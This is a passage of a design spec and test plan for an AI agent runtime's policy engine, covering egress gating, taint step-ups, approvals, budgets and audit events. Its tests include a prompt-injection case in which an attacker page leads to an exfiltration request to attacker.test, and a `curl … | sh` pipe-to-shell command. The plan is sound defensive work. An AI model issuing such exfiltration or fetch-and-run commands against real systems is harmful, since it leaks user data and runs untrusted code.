| `PolicyUnavailable` | `policy_unavailable` | `No valid policy is loaded; the owner has been told.` |
| `HardBudget{kind}` | `budget` | `The run's {kind} budget is used up.` with `{kind}` = `token` (RunTokens), `turn` (Turns), `consecutive tool error` (ConsecutiveToolErrors), `usage reporting` (UnknownUsage) |
| owner `Deny{feedback}` | `owner` | `The owner denied it.` (feedback goes in spec 16's `Owner feedback:` line, ≤ 1,500 chars, scrubbed) |

The non-policy denials in spec 16's table (`skill_scope`, inline `binding_changed`, and the handler guardrails
`vault_pin`, `secret_in_text` and `egress`, which use `reason_code` `guardrail`) are not `DenyReason`s;
§12.6 classifies them for the breaker. The audit hold (spec 08 §6.4) is not a `DenyReason`: spec 12 §6.2 step 4c
and §7.5 step 0 refuse Effect calls before evaluation; its model text `audit_integrity` / "Effect tools are blocked
until the owner checks the audit log." is spec 16 §6.6's. Expiry and post-approval `Blocked`/`BindingChanged`
outcomes are not tool results (the turn has ended); they reach the model as receipts in the next turn input, whose
wording spec 12 owns, using the same `{reason}` sentences. The exact `DenyReason` is also in the audit record
(`evaluation.deny_reason`, snake_case, e.g. `no_permit`) and on the console.

## 14. Egress connection checks

### 14.1 Same evaluator

The egress proxy and the daemon's own `HttpClient` (spec 06) call:

```rust
pub fn evaluate_connection(&self, inp: &EvalInput<'_>) -> ConnVerdict;   // inp.request.action == EgressConnect
pub enum ConnVerdict { Allow { evaluation: Evaluation },
                       Refuse { evaluation: Evaluation, card: Option<EgressCardRequest> } }
```

It runs the §5 algorithm with `action = egress_connect`, the `Connection` binding, and `ip` set to the address that
will actually be dialled — after DNS resolution and immediately before connect, so a name cannot switch to a private
address after the check [research: priorart A1b]. The caller evaluates once per dial candidate and dials only
candidates that got `Allow` (spec 06 §6.6). For spec 06's HttpClient this happens for every request and every
followed hop, on a connection used by that request only (spec 06 §7.1); no pooled or multiplexed connection carries
a request that was not itself evaluated. The proxy sees the host name even for HTTPS CONNECT ("the hostname
of the target URL is sent to the proxy server in the clear" [research: sandbox Q3e]); methods and paths are visible
only for plain-HTTP requests. The policy gate sits at the egress boundary, outside the agent's process, as in Meta's
Sentinel [research: priorart A5]. Benchmark target for `evaluate_connection` p99 on the dev machine (Intel Mac, brief
§4c): under 1 ms with the balanced preset and 20 user rules — a target, not a guarantee.

Callers and request shape. Spec 06's one egress seam, `ConnectAuthorizer` (spec 06 §6.6), is implemented in
`daromadar-runtime` (module `egress_auth`, spec 12), which depends on this crate and on `daromadar-egress`;
`daromadar-tools` and `daromadar-egress` never call the policy directly:

- The proxy and the in-run `Provider` purpose of `HttpClient` call `evaluate_connection` through
  `ConnectAuthorizer`.
- The `http_request` tool's connection check is spec 06's `ConnectAuthorizer` with `source = "daemon_tool"`, held
  by the HttpClient (no HopAuthorizer trait): `evaluate_connection` on the dialled address (guardrails, preset and
  user `egress_connect` rules), never a second tool-level evaluation. The tool's own `http_get`/`http_mutate`
  evaluation already happened at dispatch against the same origin and digest.

Spec 06's `ConnectRequest` maps onto `EvalInput` one to one (§5.2): `PolicyRequest {
workspace_id, actor_id: <run's actor>, run_id: holder.run_id, turn_id: Some(holder.turn_id), call_id: None, tool:
None, action: EgressConnect, binding, call_digest: None, provider }` with `binding = ResourceBinding::Connection { origin, ip, source, method:
http_method, provider_origin, operator_allowlisted: allow_rule.is_some() }`. The Cedar resource is
`Origin::"<origin>"` (parent `Host::"<host>"`); the context attributes are exactly those of §3 (`source`, `origin`,
`host`, `port`, `ip`, `operator_allowlisted`, `http_method` when present, `provider_origin` for source `provider`,
plus the run facts). Spec 06's own facts (`sandbox_kind`, `via`, trusted-set membership) are not context attributes:
`sandbox_kind` is `source`, `via` is the presence of `http_method`, and `destination_trusted` is computed here from
`RunPolicyState.trusted_origins`, `workspace_origins` and the active `PolicyConfig.trust` (§10.4; `[trust].origins`
counts only for source `workspace`). `EvalInput.execution_recheck` is `false` for every connection check.
`ConnVerdict` maps to spec 06's `ConnectDecision`: `Allow` → `Allow {
rule_ids }`; `Refuse` with an `Ask` evaluation → `Ask { reason }`; `Refuse` with a `Deny` evaluation → `Deny { reason
}`; the `reason` strings are those of §13.6.

Principal mapping: the per-container proxy credential identifies `(workspace, run, source)` (spec 06). Connections
without an active run are refused. Daemon traffic outside any run (model downloads, provider health checks) is not
evaluated by Cedar; spec 06 restricts it to a fixed allowlist and applies the same `daromadar_types::netblocks`
table at dial time.

### 14.2 Ask cannot park a connection

A connection cannot wait for a human. `Ask` → `Refuse` (the proxy answers 403 with a short reason header) plus an
`EgressCardRequest`: one pending approval of kind `egress` per (run, origin) (spec 13 unique pending index on
`(run_id, egress_origin)`), with an attempt counter bumped on each further refusal while the card is unexpired; a
refusal that finds the pending card past its deadline settles it `expired` and opens a new card (§13.3), so an
origin stays approvable for the whole run. Egress cards create no durable promise and nothing waits on them. The owner may answer with AllowForRun or AlwaysAllowScoped (AllowOnce is not
offered: the connection is gone); the resulting `Origin` grant makes later connections pass. `Deny` → `Refuse`
without a card.

### 14.3 Which source gets which checks

| source | guardrails | preset/user rules | taint step-up |
|---|---|---|---|
| `workspace` (any process in the workspace container) | yes | yes | yes, unless the origin is in the trusted host set, `[trust].origins` (class 3w) or the run's `workspace_origins` (§10.4) |
| `browser` (page loads and sub-resources) | yes | yes | no (resolution B12) |
| `daemon_tool` (the `http_request` tool's own connection) | yes | yes | no (already checked as `http_get`/`http_mutate` at dispatch) |
| `provider` (`api:*` provider traffic inside a run) | yes, with the provider exemption of §7.1 | yes | no |

Browser sub-resources are not stepped up because a page load fetches from many origins the model did not choose;
model-directed destinations are checked at `browser_navigate`/`browser_back` (`browser_read`), and model-supplied data
reaches pages only through `browser_interact`/`browser_secret_fill`, which step up under taint. Residual risk: a
malicious page can send whatever it already holds anywhere; it does not get data from the run except what the model
types or navigates to (spec 14 records this).

Redirects. The `http_request` tool (`EgressPurpose::ToolCall`) never follows redirects: a 3xx response is returned
to the model with its `location` origin (spec 16 owns the tool behaviour; spec 06 §7.4). Following one would contact
an origin that is not bound in `call_digest` and that no evaluation has seen. To go there the model makes a new call,
which gets its own digest, evaluation and, if needed, approval. `Provider` follows no redirects either; bounded
redirect following exists only for `ModelDownload`, whose every hop must stay inside its fixed origin set (spec 06
§7.4, no Cedar). An injected credential is never forwarded to another origin (spec 06, spec 04).

## 15. Audit, telemetry and policy-friction suggestions

- Audit event strings are owned by spec 08 §4 (spec 14 INV-14); this crate produces the payload facts and uses only
  spec 08's strings and payloads. Every audit record of an evaluation carries all determining rule ids, raised and
  discharged obligations, the policy hash and the taint — never a single "matched rule" [consult: codex Part 1
  specs/08]. That record is spec 08's common `evaluation` object (`verdict`, `deny_reason?`, `rule_ids[]`,
  `obligations[]`, `discharged[]`, `policy_version_id`, `policy_hash`, `taint_bits`, `budget`), built from
  `Evaluation`; `policy_version_id` is the `policy_versions` row of `Evaluation.policy_hash` (one row per hash, §9.1).

  | fact produced here | spec 08 event_type (§4.3, §4.4, §4.7) | emitted by / payload |
  |---|---|---|
  | tool-call evaluation (§5) | no event of its own | the `evaluation` object rides on the ledger event of the outcome: `tool_call.allowed` (Allow), `tool_call.denied` (`reason = policy`). A call refused by the audit hold is not an evaluation: spec 08 §6.4 records it as `tool_call.denied { reason: audit_integrity }` with no `evaluation`. An `Ask` is recorded by `approval.requested` (`obligations[]`), and the call stays `requested` until `tool_call.pending_approval` or the inline decision |
  | re-evaluation before execution (§13.4) | per spec 08's §4.3 re-check table | `Proceed` → `tool_call.allowed` (inline) / `tool_call.executing` (`exec:{id}`); `Blocked` → `tool_call.denied {reason: policy_recheck, recheck: blocked}` / `tool_call.failed {error_class: reeval_blocked}`; `BindingChanged` → `tool_call.denied {reason: policy_recheck, recheck: binding_changed}` / `tool_call.failed {error_class: binding_changed}`; `NeedsNewApproval` → `tool_call.pending_approval {reason: needs_new_approval}`. The `denied` forms apply only while the inline row is `requested`; once it is `allowed` (stale basis exhausted, non-`Proceed` repeat, once-grant consumption failed) the event is `tool_call.failed {error_class: reeval_blocked, blocked_by: policy | grant_unavailable}`, and a failed consumption post-turn is the same from `approved`. Each carries the re-check's `evaluation` where spec 08 lists it |
  | refused connection (§14) | `egress.denied` | spec 06 §6.8 emits it: `verdict = deny` (`reason` set by spec 06, e.g. `policy_deny`) or `ask_denied` (`reason = ask_required`), `rule_ids[]` = `Evaluation.determining`. Allowed connections are egress events (spec 06 §6.8), not audit rows |
  | approval opened / decided | `approval.requested` / `approval.decided` | `approval.requested` carries `kind` (`tool`\|`egress`\|`budget`); an egress card's further refusals bump its attempt counter and emit no second `approval.requested` (each refusal is still an `egress.denied`) |
  | approval expired / cancelled (§13.3) | `approval.expired` / `approval.cancelled` | `approval.cancelled.reason_code` is `run_cancelled`, `attempt_abandoned`, `superseded` or `run_finished` (pending egress cards of a run that reached a terminal status, and pending approvals of a run that ended failed, §13.3; spec 08 §4.4). An expired egress card emits `approval.expired` like any other kind |
  | grant created / revoked | `grant.created` / `grant.revoked` | `grant.created`: spec 08 §4.4 payload: full §11.6 `constraint` object + `grant_digest` (resolution A7); `grant.revoked` per spec 08 |
  | grant or policy-version row fails its control-MAC check (§9.5) | `control.mac_invalid` | `table`, `row_id`; recorded once per row per daemon process; requested from spec 08 |
  | control rows re-MAC'd after a host-root rotation (§9.5) | `control.mac_rekeyed` | `table` (`ControlTable` name), `rows` (count rewritten); one per table, in that table's `remac_rows` transaction, written by `daromadar-daemon` through spec 13's `ControlStore` (no `PolicyAuditFact`); spec 08 §4.4 row (write class sys/tx: one transaction spans every workspace's rows) |
  | once-grant consumed (§13.4 step 5) | `grant.consumed` | `grant_id`, `call_id`; same transaction as `tool_call.executing` |
  | policy version activated (§9.2) | `policy.activated` | recorded by `PolicyVersionStore::record_and_activate` in its transaction; payload in §9.2 step 2 |
  | reservation created (`BudgetStore::try_reserve`, §12.3) | `budget.reserved` | `reservation_id`, `turn_id`, `turn_no` (read by the store from the turn row), `attempt`, `provider_id`, `tokens`, `aux_key?` (present iff the turn fields are absent); only when a row is inserted. For an auxiliary reservation (`turn_id = None`) the three turn fields are absent and `aux_key` is present |
  | reservation closed (`reconcile`, `release`, `settle_orphans`) | `budget.reconciled` | one per reservation moved out of `open`: `reservation_id`, `state` (`reconciled`\|`released`\|`charged_unknown`), `charged_tokens`, `cache_read_input_tokens?`, `usage_source` (`unavailable` for `released` and `charged_unknown`), `soft_crossed?`, `hard_reached` (a `released` reservation charges nothing and moves no counter, so it always has no `soft_crossed` and `hard_reached = false`; `release` takes no `BudgetConfig`) |
  | hard limit reached | `budget.breaker_open` | `kind` (`run_tokens`\|`turns`\|`consecutive_tool_errors`\|`unknown_usage`, the `BudgetKind` names), `observed` (the counter when the limit was met), `limit`; run in the header. Recorded once, in the transaction whose counter update first meets the limit: `record_tool_outcome` (`consecutive_tool_errors`), `reconcile` / `settle_orphans` (`run_tokens` when `hard_reached` becomes true, and until `m4-policy` when `tokens_used` first meets the lowest soft threshold with `limit` = that threshold, §12.2; `unknown_usage`). `turn_count` is advanced by spec 13's `end_turn`, not by `BudgetStore`, so spec 12 supplies the `turns` event in that call's `Emit` |
  | breaker reset (§12.6) | `budget.breaker_reset` | `kind`; recorded by `reset_error_breaker` |

  Store implementations record these facts as data, because this crate does not depend on `daromadar-audit`:

  ```rust
  /// Audit facts recorded by BudgetStore / PolicyVersionStore in the transaction of the change that causes them
  /// (ControlMacInvalid: by GrantStore / PolicyVersionStore on the read that detects it, class `after`).
  /// daromadar-store-pg converts each into spec 08's NewAuditEvent (event_type in the comment) in that transaction;
  /// MemBudgetStore and MemPolicyVersionStore append them to a list that the contract macros read (`facts()`).
  pub enum PolicyAuditFact {
      BudgetReserved { reservation_id: ReservationId, run_id: RunId, turn_id: Option<TurnId>,
                       attempt: Option<u32>, aux_key: Option<AuxKey>, provider: ProviderId,
                       tokens: u64 },                                                             // budget.reserved
      BudgetReconciled { reservation_id: ReservationId, run_id: RunId, state: ReservationState, charged_tokens: u64,
                         cache_read_input_tokens: Option<u64>, usage_source: UsageSource,
                         soft_crossed: Option<u64>, hard_reached: bool },                         // budget.reconciled
      BreakerOpen { run_id: RunId, kind: BudgetKind, observed: u64, limit: u64 },                    // budget.breaker_open
      BreakerReset { run_id: RunId, kind: BudgetKind },                                           // budget.breaker_reset
      PolicyActivated { policy_version_id: PolicyVersionId, version_no: u32, hash: PolicyHash,
                        previous_hash: Option<PolicyHash>, toml_digest: [u8; 32],   // SHA-256 of source_toml
                        previous_version_id: Option<PolicyVersionId>,
                        preset: String, source: ActivationSource, warnings: u32 },                // policy.activated
      ControlMacInvalid { table: ControlTable, row_id: uuid::Uuid,
                          status: MacStatus /* Invalid | Missing only */ },                       // control.mac_invalid
  }
  ```

- Span attributes are spec 08 §12.3 S5's (`daromadar.policy.evaluate`): `daromadar.policy.action`,
  `daromadar.policy.verdict`, `daromadar.policy.rule_ids` (array of all determining ids), `daromadar.policy.obligations`
  (kinds array), `daromadar.policy.grants` (discharging grant ids, array), `daromadar.policy.hash` (hex),
  `daromadar.policy.version_id`, `daromadar.policy.deny_reason?` (snake_case `DenyReason`). No argument values.
- Policy-friction suggestions (`friction` module): from approval statistics (spec 08 analytics over
  `daromadar.approvals` / ClickHouse `approvals`), for each `(action, rule_id, constraint key)` with at least
  `suggest.min_approvals` (default 5) Allow* decisions and zero Deny decisions in the last `suggest.window` (default
  `"30d"`; both `daromadar.toml [suggest]`, §13.3), produce a `Suggestion { rule_toml: String, evidence: Vec<ApprovalId> }` containing an `allow` rule with
  `overrides` for the asking rule and the narrowest conditions seen (exact domains/paths/methods; never `binaries`,
which cannot narrow a shell command, §4.2). Also
  suggested: `[trust].origins` entries for origins that raised repeated workspace-CONNECT `TaintStepUp` approvals,
  and `[trust].tool_origins` entries for origins that raised repeated `http_get`/`browser_read` `TaintStepUp`
  approvals. Suggestions are shown
  in the console and by `daromadar policy suggest`; they are never applied automatically. Applying one means the owner
  edits `policy.toml` (or uses the console's apply button, which shows the diff, requires re-authentication and
  creates a new policy version through §9.2).

```rust
pub struct ApprovalStat { pub action: PolicyAction, pub rule_id: Option<String>, pub constraint_key: String,
                          pub allows: u32, pub denies: u32, pub last_ms: i64, pub sample: Vec<ApprovalId> }
pub fn suggestions(stats: &[ApprovalStat], current: &PolicySnapshot, cfg: &SuggestConfig) -> Vec<Suggestion>;
```

A suggestion is suppressed if the proposed rule would match a guardrail-forbidden case, if an equivalent rule
already exists, or if it has no narrowing condition (for example any `workspace_exec` suggestion, §4.2).

## Tests

Placement (spec 11 §3.4): tests of a feature that a later milestone builds run with that milestone, as L2, V2, V3 and
B2 say for their cases. Among them, with `m4-policy`: the `strict` half of S2, C3, C2's override cases and E1 row 18
(overrides), L1 and the raw-file case of E4 (raw `.cedar` files), V3's `preset = "strict"` boot case (its case with an
extra forbid runs from M2; §6.1 "By milestone"), and T3 to T5b (the trusted host set and the step-up arms other than
`DevEffect`, §10.3); S3's `dev_effect` step-up case runs from M2. E4 itself and E1 row 2 run from M2, because they
test §5.1 step 3, which M2 builds: they get the erroring forbid from a crate-internal `#[cfg(test)]` constructor that
builds a policy set from Cedar text, since `policy.toml` cannot express it; only E4's case that loads the same forbid
from a `cedar_files` entry waits for `m4-policy`. `until_m4_policy_refusals` runs at M2 until `m4-policy` removes
it: a `policy.toml` with `preset = "strict"`, with a rule that has `overrides`, and with a non-empty `cedar_files`
each fail `load` with `UntilM4Policy` naming the feature, and a non-default `[lint]` list loads and changes the hash.
Fast tier (`cargo nextest run -p daromadar-policy --lib`; no I/O; fixtures inline or under `testdata/`):

- S1 `SCHEMA_TEXT` parses with zero warnings; every `PolicyAction::cedar_name` is declared; every action's resource
  type matches table §4.2.
- S2 every preset (`balanced`, `strict`, `none`) and the guardrails compile and pass `ValidationMode::Strict`; the
  generated Cedar equals the snapshot files `testdata/presets/{balanced,strict,guardrails}.cedar` (the text in §7).
  The guardrail snapshot is regenerated from `daromadar_types::netblocks`; a change to spec 06's table changes the
  snapshot in the same commit.
- S3 feature `dev-tools`: without it, `dev_effect` in `policy.toml` → `UnknownAction` and `schema_text()` lacks the
  action; with it, the action is declared, both presets give `Deny(NoPermit)` for it, an `ask` rule on it gives
  `Ask[RuleAsk]`, a tainted run adds `TaintStepUp`, and the policy hash differs from the release build's.
- C1 compiler: each condition key alone and combined produces the §6.4 form (snapshot per case); escaping of `"`,
  `\`, newline and tab in reasons. Paths: `/w/d/**` matches `/w/d` and `/w/d/x` but not `/w/dx`; a forbid on
  `/workspace/s/**` denies `workspace_grep` with base `/workspace` and base `/workspace/s` but not base
  `/workspace/t`; an allow on `/workspace/s/**` does not permit grep on `/workspace`; a forbid/ask rule with `paths`
  loads with `PathsNotExclusive` unless `workspace_exec` is forbidden or asked.
- N1 normalisation (§4.4): `https://[2001:db8::1]:8443` ≠ `https://[2001:db8::1:8443]`; a CONNECT
  `[2001:db8::1]:443` → `https://[2001:db8::1]`, with `host` fact `2001:db8::1`.
- C2 compile errors, one test each: unknown key, bad version, invalid/duplicate/reserved rule id, unknown action,
  condition not applicable, bad domain/path/handle/method pattern, missing reason, override of a forbid/guardrail/
  missing id, override on a non-allow rule, disabling a guardrail, soft threshold ≥ max, a `[guardrails]
  blocked_cidrs` key (unknown key: ranges live in `egress.extra_blocked_cidrs`).
- C3 overrides: the rewritten target gets one `unless` per overriding rule; truth-table row 18 holds; a tainted run
  still gets TaintStepUp on the overridden case.
- C4 `binaries` warnings: `binaries = ["git"]` loads with `BinariesNeverMatch` and never matches a `workspace_exec`
  call (`git status; curl … | sh` and plain `git status` both evaluate as `binary = "sh"`); `binaries = ["sh"]`
  matches every call.
- L1 raw `.cedar`: missing `@id`, duplicate `@id`, `@ask` on forbid, unknown annotation, template, parse error, and a
  schema-invalid attribute access each fail `load` — and the engine stays `Unavailable` (all evaluations
  `Deny(PolicyUnavailable)`). Schema validation errors fail closed.
- L2 (at `m4-policy`, with `reload`) a failed hot reload keeps the previous
  snapshot active; a successful one swaps it; an evaluation holding the old
  `Arc` completes with the old hash.
- V1 policy hash is stable for equal inputs and changes when any rule, raw file, budget value, trust origin or
  `extra_blocked_cidrs` entry changes.
- V2 `MemPolicyVersionStore` + `reload`: a new hash records one `PolicyActivated` fact with the given `source`
  (`startup` from M2; `cli`, `console`, `api`, `sighup` at `m4-policy`)
  and the previous hash; re-activating an older stored hash records one;
  reloading the hash that is already active records none; `--dry-run` records none; `preset = "none"` is reported as
  `custom`.
- V3 sealed vault (§9.5), with a test `ControlMacKey` that can be sealed: boot sealed with files equal to the
  built-in → the `builtin_balanced` snapshot is active, `sealed_hold()` false, its row has `control_mac` NULL and is
  labelled built-in; boot sealed with `preset = "strict"` or an extra forbid → the built-in row is recorded,
  `sealed_hold()` true and `evaluate` of an otherwise-allowed call returns `Deny(PolicyUnavailable)` (sealed_hold); a
  sealed `reload` of a changed file → `VaultSealed`, nothing recorded, hold set; unseal clears the hold; boot sealed
  with a broken file → `Unavailable`; `reload` while sealed → `VaultSealed`, nothing recorded, previous snapshot kept;
  unseal → the file policy is recorded with a MAC and activated with `source = startup`; seal again → the file
  policy stays active; a stored row whose `cedar_text` was altered → `MacStatus::Invalid`, `explain` says
  "unverified", one `ControlMacInvalid` fact. `version_digest` is stable and changes with
  every covered column. Placement: the two sealed `reload` cases run at `m4-policy` (with
  `reload`); "unseal clears the hold", the unseal activation and "seal again" run at
  `m4-vault-wiring` (with unseal); the boot, broken-file, MAC and digest cases run from M2.
- V4 host-root rotation (§9.5; the daemon-level case is spec 14 SEC-POL-06), with a test `ControlMacKey` whose key
  can be replaced and `MemGrantStore` / `MemPolicyVersionStore`: a valid grant and policy row re-MAC'd with the
  previous key's verification and the new key's MAC verify `Valid` under the new key and the grant still
  discharges; a wrong-MAC grant left untouched stays `Invalid`; during the switch `verify` gives `KeyUnavailable`
  and `candidates()` is empty; without the re-MAC both rows are `Invalid` under the new key.
- E1 truth table §5.3: one test per row (rows 1–20).
- E2 forbid beats everything: for each guardrail, a request satisfying it with every grant kind present and a
  matching plain permit and user allow rule → `Deny(Forbidden)`.
- E3 Deny reasons: forbid-caused Deny lists the forbid ids (pins Probe on `reason()`); no-permit Deny lists none.
- E4 evaluation error: a forbid that passes strict validation but errors at runtime (Long overflow:
  `context.run_tokens_used + 9223372036854775807 > 0` with `run_tokens_used ≥ 1`) → `Deny(EvaluationError)` even
  though a plain permit matches. From M2 the forbid comes from the `#[cfg(test)]` constructor (placement above); from
  `m4-policy` a second case loads it from a raw `.cedar` file.
- E5 mixed permits: P+A, A+B with partial grants, A+B with both grants (rows 6–9) on several actions.
- E6 every determining permit is reported in `Evaluation.determining`, sorted.
- E7 `unattended`: `true` for `scheduled` and `followup`, `false` for `interactive` and `api`; a rule
  `triggers = ["followup"]` and a raw-Cedar `context.unattended` rule both match a followup run.
- G1 grant scope mismatch: other workspace, other actor, other action, other run, other origin, other method, other
  handle, path outside prefix, digest differs, revoked, expired, uses exhausted → not discharged; a once grant for
  another `call_id` (same digest), or the call's own once grant outside the §13.4 re-check (`execution_recheck =
  false`) → not discharged. A `SoftBudget` `AnyResource` Run grant discharges SoftBudget on `http_get`,
  `workspace_read` and `memory_read`.
- G2 guardrail IP, driven by `daromadar_types::netblocks`: for every row, an address inside it is denied by the forbid
  of its class (`guard-blocked-ip`, `-loopback`, `-private`); `::1` is decided by the loopback forbid, not by `::/96`;
  an IPv6 address outside `2000::/3` and not in a listed row is denied; IPv4-mapped IPv6 is normalised to IPv4 first;
  each `extra_blocked_cidrs` entry is denied with no exception; a public address is not denied. Exceptions:
  `operator_allowlisted = true` lifts `-private` only; `source = provider` + `provider_origin` +
  `operator_allowlisted` lifts `-loopback`; nothing lifts `guard-blocked-ip` (metadata `169.254.169.254` with every
  fact set is still denied). Mixed-family comparison behaviour pinned (Probe §7.1).
- G3 taint-before-grant: a TaintStepUp grant created before `tainted_at_ms` does not discharge; one created after does;
  one created after but before a new taint bit arrived does not (`taint ⊆ snapshot` rule).
- G4 `grants_for_decision`: shape table §11.3 for each obligation × decision × approval kind; capping of
  TaintStepUp/SoftBudget to run scope; AlwaysAllowScoped refused for `workspace_exec`, interpreter binaries,
  `schedule_manage` and `dev_effect`; AllowOnce not offered for egress cards; budget kind offers AllowForRun and Deny
  only; Deny creates no grant; for a browser call whose resource or frame origin is `null`, only AllowOnce and Deny
  are offered, and a hand-built `Origin{null}` / `HandleAtOrigin{.., null}` grant never matches (§4.2, §11.2 rule 7);
  `browser_back` binds to the `back_target` origin, and a back target equal to the current top origin opens no
  destination.
- G5 `assert_grant_store_contract!` against `MemGrantStore`: insert, candidates filtering, consume_once exactly once
  under concurrent callers, consume_once with a `call` other than the grant's `once_call_id` (or on a non-once grant)
  fails without change, revoke; plus a round-trip case per `GrantConstraint` kind (§11.6): insert, read back
  through `candidates()`, and assert `matches()` gives the same answer as on the inserted value for a table of
  near-miss requests (other method, other handle, child path for an exact `Path` grant, sibling path for a
  `PathPrefix` grant, `dir` + `"x"` prefix trick, other scope, other op, wider taint for a TaintStepUp snapshot, a
  higher soft threshold); a row with an undecodable `constraint` is never a candidate. MAC cases (§9.5): a row
  whose immutable column was changed after insert (action, constraint, scope, run, expiry, taint snapshot), whose
  `grant_digest` column differs from the recomputed one, or whose `control_mac` is NULL is never a candidate and
  records one `ControlMacInvalid`; with the key sealed `insert` fails with `KeyUnavailable`, `candidates()` is empty
  (the evaluation becomes `Ask`), and `revoke` succeeds; changing only `uses_remaining` or `revoked_at_ms` does not
  fail the MAC (documented residual risk).
- G6 `grant_digest`: GD1 and GD2 byte-exact and digest-exact (§11.6); changing any covered field changes the digest; mutable
  fields (`use_count`, revocation) do not; `methods` order does not.
- T1 taint sources table §10.1, one test per row; T2 taint never shrinks; T3 trusted host set: owner URLs, `--trust`,
  skill domains, `[trust].tool_origins` included; `[trust].origins` not included for http_get/browser_read; a
  model-directed origin whose own call added taint is NOT included; post-taint
  contacted origins and browser sub-resources excluded; bare domains in task text not extracted.
- T4 step-up set: each action × tainted/untainted × trusted/untrusted destination × vault handle; browser snapshot
  of an untrusted already-loaded page does not step up; `egress_connect` from browser does not step up.
- T5 first-origin injection (spec 14 SEC-INJ-02): untainted run, `browser_navigate https://attacker.test/` (result
  taints the run with `BROWSER | WEB`, origin not added to the trusted set), then `http_request GET
  https://attacker.test/?d=…` → `Ask[TaintStepUp]`; the same with `http_request` as the first call.
- T5b registry origins are workspace-only (§10.4 class 3w): with the default policy and an untainted run,
  `http_request GET https://github.com/a/b/issues/1` taints the run. Then `http_request GET https://github.com/x/y?d=…`
  → `Ask[TaintStepUp]`, `browser_navigate https://github.com/x` → `Ask[TaintStepUp]`, and a workspace CONNECT to
  `https://github.com` → `Allow` (class 3w). In strict, an untainted `http_request GET https://pypi.org/` matches
  `str-net-read-new` (Ask) and a workspace CONNECT to it matches `str-egress-ws-trusted`.
- T6 derived runs: a Followup run, a continuation run and a run fired by a schedule created by a tainted run start
  with the parent's taint and trusted set, `tainted_at_ms` = creation time; a TaintStepUp grant from the parent run
  does not discharge in the child; `workspace_origins` starts empty.
- T7 workspace origins (§10.4 class 5): clean run, workspace CONNECT to `https://example.org` → Allow, its
  `before_first_byte` sets `FILE_FROM_NETWORK` and adds the origin; a second CONNECT to the same origin → Allow (no
  `TaintStepUp`); a CONNECT to a new host → `Ask[TaintStepUp]`; of two connections to different origins evaluated
  while the run was clean, only the one whose `before_first_byte` commits first is added (the second proceeds, and a
  later CONNECT to its host → `Ask[TaintStepUp]`); a connection evaluated after taint is set is not added; `http_request
  GET https://example.org/` in the same run → `Ask[TaintStepUp]` (class 5 is workspace-only); strict preset:
  `str-egress-ws-trusted` matches a class-5 origin.
- T8 default `[trust].origins`: omitting the key yields exactly the eleven package-registry origins of §6.1 (each a
  normalised origin, part of the policy hash); `origins = []` yields none. An omitted `tool_origins` yields an empty
  set; `tool_origins = ["https://github.com"]` loads with the `TRUST_SHARED_HOST` warning; `null` in `origins` or
  `tool_origins` (or `--trust null`) is rejected (`TrustOrigin`).
- B1 hard limits at tool-call time and turn start (tokens, turns, errors, unknown usage), boundary values (limit − 1,
  limit, limit + 1).
- B2 (at `m4-policy`, with budget approvals) soft thresholds: crossing raises
  SoftBudget once; a run grant at threshold t discharges t but not the next one.
- `soft_threshold_acts_as_hard_until_m4_policy` (M2 until `m4-policy`, §12.2): B1's boundary cases at a soft threshold
  t (t − 1 allowed, t and t + 1 denied) give `Deny(HardBudget{RunTokens})` at tool-call time and `Deny` at turn start,
  never `SoftBudget` or `NeedsApproval`; a call denied this way counts as `PolicyDenied`. Its store half is a case of
  `assert_budget_store_contract!`, `soft_threshold_breaker_open_once`: the `reconcile` that first makes
  `tokens_used ≥ t` records `budget.breaker_open {kind: run_tokens, observed: tokens_used, limit: t}` once; the same
  through `settle_orphans` (a `charged_unknown` reservation); a `reconcile` that jumps past two thresholds records one
  event with the lower one; later reconciles, a higher threshold and idempotent repeats record none.
- B3 charging over `daromadar_types::usage::Usage`: reported, derived, unavailable fields; `uncached = input −
  cache_read − cache_write` saturating; reasoning not added on top of output; cache reads excluded; an unavailable
  cache field counts as 0; source = weakest of input/output.
- B4 unknown usage: reservation charged in full; counter increments and resets; limit reached → Deny(UnknownUsage);
  `settle_orphans` after a simulated crash charges the open reservation of the crashed attempt and increments the
  counter; the next attempt reserves anew. `settle_orphans(AllOpen)` after a simulated crash during compaction with no
  open attempt charges the auxiliary reservation; afterwards `view().tokens_reserved_open` (Cedar `run_tokens_reserved`) = 0, and a `try_reserve` of
  exactly `hard_limit − used` succeeds.
- B5 budget races: `assert_budget_store_contract!` against `MemBudgetStore` — 32 concurrent `try_reserve` calls where
  exactly k fit → exactly k succeed; reconcile/release/settle_orphans idempotent; state table §12.3; an auxiliary
  reservation (`turn_id = None`) counts against the run's limit and records `BudgetReserved` without turn fields and
  with its `aux_key`. `settle_orphans(Attempt)` leaves another open reservation of the same run (auxiliary) untouched,
  and that reservation's later `reconcile` records the reported usage; `Aux` scope skips ids in `live`; all three
  scopes are idempotent. These cases are part of `assert_budget_store_contract!`. Audit facts
  (§15): exactly k `BudgetReserved` facts and none for the rejected calls; one `BudgetReconciled` per reservation
  leaving `open`, with the terminal `state` and `usage_source = unavailable` for `released`/`charged_unknown`;
  idempotent repeats record none; `BreakerOpen{run_tokens}` once when `hard_reached` first becomes true and
  `BreakerOpen{unknown_usage}` once when the unknown-usage counter first meets its limit.
- B6 error breaker: the §12.6 status table row by row (spec 16 statuses → class, including `policy_unavailable`,
  `skill_scope`, `binding_changed` and `audit_integrity`, and `guardrail` for the handler guardrails); Success resets,
  ToolError/PolicyDenied increment, OwnerDenied/Pending do not; parallel overshoot bounded by calls in flight; reset
  by owner. `BreakerOpen{consecutive_tool_errors, observed, limit}` is recorded once on reaching the limit and not on
  later increments; `reset_error_breaker` records `BreakerReset{consecutive_tool_errors}`; after a reset the breaker
  can open (and record) again.
- B7 cache-read cap flag.
- A1 approval summary: all fields present; long strings truncated with hash; a planted secret in args is scrubbed
  (using a fake `scrub` that replaces a planted test secret with `[REDACTED:test]`; the real-Scrubber path is
  covered by spec 12's dispatcher tests); untrusted-origin text flagged; `program` shown as label only.
- A2 expiry per trigger origin and kind: interactive and api → `ttl_interactive`; scheduled and followup →
  `ttl_unattended`; egress → `egress_card_ttl`; `expires_at_ms` equals the promise deadline.
- A3 re-evaluation outcomes: Proceed (consumes once-grants in the claiming transaction), Blocked (new forbid after
  approval; grant revoked between decision and execution), NeedsNewApproval (taint grew), BindingChanged (recomputed
  digest differs, e.g. the page navigated during an inline wait); a second consumer of the same once-grant gets
  Blocked. Sibling calls: two call ids with identical arguments and binding (equal `call_digest`) and one AllowOnce
  decision for the first. The sibling gets `Ask` (once with a Read-class tool, once with an Effect-class tool), and
